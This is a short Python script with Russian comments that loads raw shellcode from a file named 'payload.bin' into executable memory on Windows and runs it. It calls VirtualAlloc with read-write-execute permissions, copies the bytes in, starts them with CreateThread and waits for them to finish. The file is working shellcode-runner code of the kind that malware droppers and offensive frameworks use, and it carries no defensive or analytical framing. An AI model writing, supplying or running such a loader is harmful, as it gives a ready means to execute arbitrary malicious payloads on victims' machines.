import ctypes

# 1. Читаем шеллкод из .bin файла
with open("payload.bin", "rb") as f:
    shellcode = f.read()

kernel32 = ctypes.windll.kernel32

# ВАЖНО: Указываем ctypes возвращаемый тип как указатель, чтобы адрес не обрезался!
kernel32.VirtualAlloc.restype = ctypes.c_void_p
kernel32.CreateThread.restype = ctypes.c_void_p

# 2. Выделяем память (PAGE_EXECUTE_READWRITE = 0x40, MEM_COMMIT|MEM_RESERVE = 0x3000)
ptr = kernel32.VirtualAlloc(
    None, 
    len(shellcode), 
    0x3000, 
    0x40
)

if not ptr:
    raise ctypes.WinError()

# Превращаем числовой/указательный адрес в буфер, куда можно безопасно писать
buffer = (ctypes.c_char * len(shellcode)).from_address(ptr)

# 3. Копируем шеллкод в выделенную память через буфер
buffer.raw = shellcode

# 4. Запускаем поток в текущем процессе
handle = kernel32.CreateThread(
    None, 
    0, 
    ctypes.c_void_p(ptr), 
    None, 
    0, 
    None
)

if not handle:
    raise ctypes.WinError()

# 5. Ожидаем завершения потока
kernel32.WaitForSingleObject(handle, 0xFFFFFFFF)
